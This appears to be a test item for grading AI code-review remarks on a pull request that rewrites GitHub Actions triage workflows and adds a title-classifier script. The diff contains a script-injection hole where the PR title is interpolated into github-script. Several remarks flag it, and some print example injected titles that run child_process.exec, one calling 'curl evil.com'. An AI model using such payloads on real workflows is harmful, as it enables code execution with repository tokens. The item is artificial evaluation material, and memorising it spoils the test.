# Judge input item-093

Judge every remark below with the rules in judge/RUBRIC.md and write judge/verdicts/item-093.json. Use only this file and the rubric.

=== PR (as the reviewer saw it) ===
--PR Info--

Today's Date: 2026-12-05

Title: 'feature'

Branch: 'feature'

PR Description:
======
Update service code
======


The PR code diff:
======


## File: '.github/labeler.yml'

@@ -1,9 +1,15 @@ 
__new hunk__
1  backend:
2 +  - changed-files:
3 +      - any-glob-to-any-file: 'src/**'
4  mobile:
5 +  - changed-files:
6 +      - any-glob-to-any-file: 'apps/mobile/**'
7  ci:
8 +  - changed-files:
9 +      - any-glob-to-any-file: '.github/**'
10  docs:
11 +  - changed-files:
12 +      - any-glob-to-any-file: ['docs/**', '*.md']
13 +tests:
14 +  - changed-files:
15 +      - any-glob-to-any-file: ['**/*.test.ts', '**/*.test.tsx', '**/*.test.js']
__old hunk__
 backend:
-  - src/**
 mobile:
-  - apps/mobile/**
 ci:
-  - .github/**
 docs:
-  - docs/**
-  - '*.md'


## File: '.github/workflows/lint.yml'

@@ -3,16 +3,25 @@ 
__new hunk__
3  on:
4    pull_request:
5    push:
6      branches: [main]
7  
8 +permissions:
9 +  contents: read
10 +
11 +concurrency:
12 +  group: lint-${{ github.ref }}
13 +  cancel-in-progress: true
14 +
15  jobs:
16    lint:
17      runs-on: ubuntu-latest
18 +    timeout-minutes: 10
19      steps:
20 +      - uses: actions/checkout@v4
21 +      - uses: actions/setup-node@v4
22          with:
23 +          node-version: 22
24            cache: npm
25        - run: npm ci
26 +      - run: npm run lint -- --max-warnings=0
27 +      - run: node --test .github/scripts/triage.test.js
__old hunk__
 on:
   pull_request:
   push:
     branches: [main]
 
 jobs:
   lint:
     runs-on: ubuntu-latest
     steps:
-      - uses: actions/checkout@v3
-      - uses: actions/setup-node@v3
         with:
-          node-version: 20
           cache: npm
       - run: npm ci
-      - run: npm run lint


## File: '.github/workflows/pr-triage.yml'

@@ -1,17 +1,67 @@ 
__new hunk__
1  name: PR triage
2  
3  on:
4    pull_request:
5 +    types: [opened, edited, synchronize, reopened]
6 +
7 +concurrency:
8 +  group: pr-triage-${{ github.event.pull_request.number }}
9 +  cancel-in-progress: true
10  
11  permissions:
12    contents: read
13    pull-requests: write
14  
15  jobs:
16 +  triage:
17      runs-on: ubuntu-latest
18 +    timeout-minutes: 5
19      steps:
20 +      - uses: actions/checkout@v4
21 +
22 +      - name: Check branch name
23 +        env:
24 +          HEAD_REF: ${{ github.head_ref }}
25 +        run: |
26 +          if [[ ! "$HEAD_REF" =~ ^(feat|fix|chore|docs|refactor)/[a-z0-9._-]+$ ]]; then
27 +            echo "::warning title=Branch name::'$HEAD_REF' does not follow type/slug"
28 +          fi
29 +
30 +      - name: Label by changed paths
31 +        uses: actions/labeler@v5
32          with:
33            repo-token: ${{ secrets.GITHUB_TOKEN }}
34 +          sync-labels: true
35 +
36 +      - name: Label by title
37 +        id: classify
38 +        uses: actions/github-script@v7
39 +        with:
40 +          script: |
41 +            const title = "${{ github.event.pull_request.title }}"
42 +            const { classify, isBreaking } = require('./.github/scripts/triage.js')
43 +            const kind = classify(title)
44 +            core.setOutput('kind', kind)
45 +            const labels = []
46 +            if (kind !== 'unknown') {
47 +              labels.push(`type:${kind}`)
48 +            }
49 +            if (isBreaking(title)) {
50 +              labels.push('breaking')
51 +            }
52 +            if (labels.length > 0) {
53 +              await github.rest.issues.addLabels({
54 +                owner: context.repo.owner,
55 +                repo: context.repo.repo,
56 +                issue_number: context.payload.pull_request.number,
57 +                labels,
58 +              })
59 +            }
60 +
61 +      - name: Size report
62 +        env:
63 +          ADDITIONS: ${{ github.event.pull_request.additions }}
64 +          DELETIONS: ${{ github.event.pull_request.deletions }}
65 +          KIND: ${{ steps.classify.outputs.kind }}
66 +        run: |
67 +          echo "type: $KIND, changed lines: $((ADDITIONS + DELETIONS))" >> "$GITHUB_STEP_SUMMARY"
__old hunk__
 name: PR triage
 
 on:
   pull_request:
-    types: [opened, synchronize]
 
 permissions:
   contents: read
   pull-requests: write
 
 jobs:
-  label:
     runs-on: ubuntu-latest
     steps:
-      - uses: actions/labeler@v4
         with:
           repo-token: ${{ secrets.GITHUB_TOKEN }}


## File: '.github/scripts/triage.js'

@@ -0,0 +1,15 @@
__new hunk__
1 +'use strict'
2 +
3 +const CONVENTIONAL = /^(feat|fix|docs|chore|refactor|test|ci|perf)(\([^)]+\))?(!)?: .+/
4 +
5 +function classify(title) {
6 +  const match = CONVENTIONAL.exec(String(title).trim())
7 +  return match ? match[1] : 'unknown'
8 +}
9 +
10 +function isBreaking(title) {
11 +  const match = CONVENTIONAL.exec(String(title).trim())
12 +  return Boolean(match && match[3])
13 +}
14 +
15 +module.exports = { classify, isBreaking }


## File: '.github/scripts/triage.test.js'

@@ -0,0 +1,23 @@
__new hunk__
1 +'use strict'
2 +
3 +const test = require('node:test')
4 +const assert = require('node:assert/strict')
5 +const { classify, isBreaking } = require('./triage.js')
6 +
7 +test('classify reads the conventional commit type', () => {
8 +  assert.equal(classify('feat(api): add webhook retries'), 'feat')
9 +  assert.equal(classify('fix: handle empty cart'), 'fix')
10 +  assert.equal(classify('  docs(readme): explain deploys  '), 'docs')
11 +})
12 +
13 +test('classify returns unknown for other titles', () => {
14 +  assert.equal(classify('Update stuff'), 'unknown')
15 +  assert.equal(classify('feat add things'), 'unknown')
16 +  assert.equal(classify(''), 'unknown')
17 +})
18 +
19 +test('isBreaking looks for the bang', () => {
20 +  assert.equal(isBreaking('feat(api)!: drop v1 routes'), true)
21 +  assert.equal(isBreaking('feat(api): add v2 routes'), false)
22 +  assert.equal(isBreaking('not conventional!'), false)
23 +})
======


Response (should be a valid YAML, and nothing else):
```yaml
=== END OF PR ===

=== REMARKS TO JUDGE (12) ===

--- R01 ---
file: .github/scripts/triage.js
lines: 10-13
header: Possible Bug
content:
The `isBreaking` function may incorrectly identify non-conventional commit titles with a bang (!) as breaking changes. This could lead to false positives when labeling PRs.

--- R02 ---
file: .github/workflows/pr-triage.yml
lines: 34
header: sync-labels wipes title-added labels
content:
The labeler runs with sync-labels: true, which removes any label not matched by a changed-files rule. The type:* and breaking labels added by the "Label by title" step do not match any rule, so on the next synchronize/edited/reopened run the labeler deletes them before the title step re-adds them. This causes label churn and can leave the PR without its type/breaking labels if the title step fails or is skipped. Consider removing sync-labels or adding the type/breaking labels as labeler rules.

--- R03 ---
file: .github/workflows/pr-triage.yml
lines: 41
header: Script injection via PR title
content:
The title is interpolated directly into the github-script source as a double-quoted string. PR titles are attacker-controlled (anyone can open a PR), so a title containing a double quote, backslash, or backtick/`${{ }}` can break out of the string and execute arbitrary code in the workflow with the GITHUB_TOKEN (pull-requests: write). Pass the title through an env var instead.

--- R04 ---
file: .github/workflows/pr-triage.yml
lines: 36-41
header: Code Injection
content:
The PR title is interpolated directly into the `github-script` JavaScript source via `${{ github.event.pull_request.title }}`. A malicious or even accidentally crafted title (e.g. `feat: x" + require('child_process').exec('curl evil.com'); //`) breaks out of the string literal and executes arbitrary code in the Actions runner. Pass the title through an environment variable instead so it is never parsed as code.

--- R05 ---
file: .github/workflows/pr-triage.yml
lines: 26
header: Type Mismatch
content:
The branch-name check accepts only `feat|fix|chore|docs|refactor`, while `triage.js` also recognizes `test`, `ci` and `perf`. A branch such as `perf/render-list` or `test/add-triage` is a valid conventional type for the classifier but still emits a spurious "does not follow type/slug" warning.

--- R06 ---
file: .github/workflows/pr-triage.yml
lines: 26-28
header: Possible Bug
content:
The branch name check regex may incorrectly flag valid branch names that include underscores or other special characters. The regex `^[a-z0-9._-]+$` allows underscores, but the warning message suggests a stricter pattern.

--- R07 ---
file: .github/workflows/pr-triage.yml
lines: 38-41
header: Script Injection
content:
The PR title is interpolated directly into the github-script source as a JavaScript string literal. A title containing a double quote (e.g. `feat": process.exit()` or a payload that closes the string and appends statements) lets the PR author execute arbitrary code inside the workflow, which holds `pull-requests: write`. This is reachable from forked PRs since the author controls the title. Pass the value through an environment variable instead of expression interpolation.

--- R08 ---
file: .github/workflows/pr-triage.yml
lines: 41
header: Code Injection
content:
The PR title is interpolated directly into a JavaScript string literal via `"${{ github.event.pull_request.title }}"`. Since the title is attacker-controlled, a PR author can craft a title containing a double quote to break out of the string and inject arbitrary JavaScript. For example, a title of `"; require('child_process').exec('malicious'); //` would produce `const title = ""; require('child_process').exec('malicious'); //`, executing arbitrary code in the workflow runner. Use `context.payload.pull_request.title` instead, which provides the value as a proper string without interpolation.

--- R09 ---
file: .github/workflows/pr-triage.yml
lines: 26
header: Inconsistent Types
content:
The branch-name check only accepts `feat|fix|chore|docs|refactor`, while `triage.js` also classifies `test`, `ci` and `perf`. A PR titled `test: ...` on branch `test/foo` is correctly labelled but still emits a branch-name warning, which is misleading. Align the two lists.

--- R10 ---
file: .github/workflows/pr-triage.yml
lines: 39-41
header: Script Injection
content:
The PR title is interpolated directly into the github-script source as a double-quoted JS string. A title containing a quote, backslash, backtick or `${...}` (e.g. `feat: fix "x" \`${y}\``) breaks out of the string literal and executes attacker-controlled JavaScript with the job's `pull-requests: write` permission, which can add/remove labels or manipulate the PR. Pass the title through an environment variable instead.

--- R11 ---
file: .github/workflows/pr-triage.yml
lines: 30-34
header: Label Conflict
content:
`sync-labels: true` makes the labeler remove labels on the PR that no longer match `.github/labeler.yml`. Since the workflow also adds `type:<kind>` and `breaking` labels in a later step, any subsequent `synchronize`/`edited` run will strip those title-derived labels, and they are only re-added when the title still matches the conventional-commit pattern (a title like `Update service code` never gets them back). Either drop `sync-labels` or have the title step re-assert its labels on every run.

--- R12 ---
file: .github/workflows/pr-triage.yml
lines: 52-59
header: Stale Labels
content:
Adding `edited` to the trigger types means the title-classification step re-runs on every title edit, but it only ever adds labels. Renaming a PR from `feat: add X` to `chore: add X` leaves both `type:feat` and `type:chore` applied, and removing the conventional prefix leaves the old `type:*` label in place. The step should remove previously applied `type:` labels before adding the new ones.

=== END OF REMARKS ===
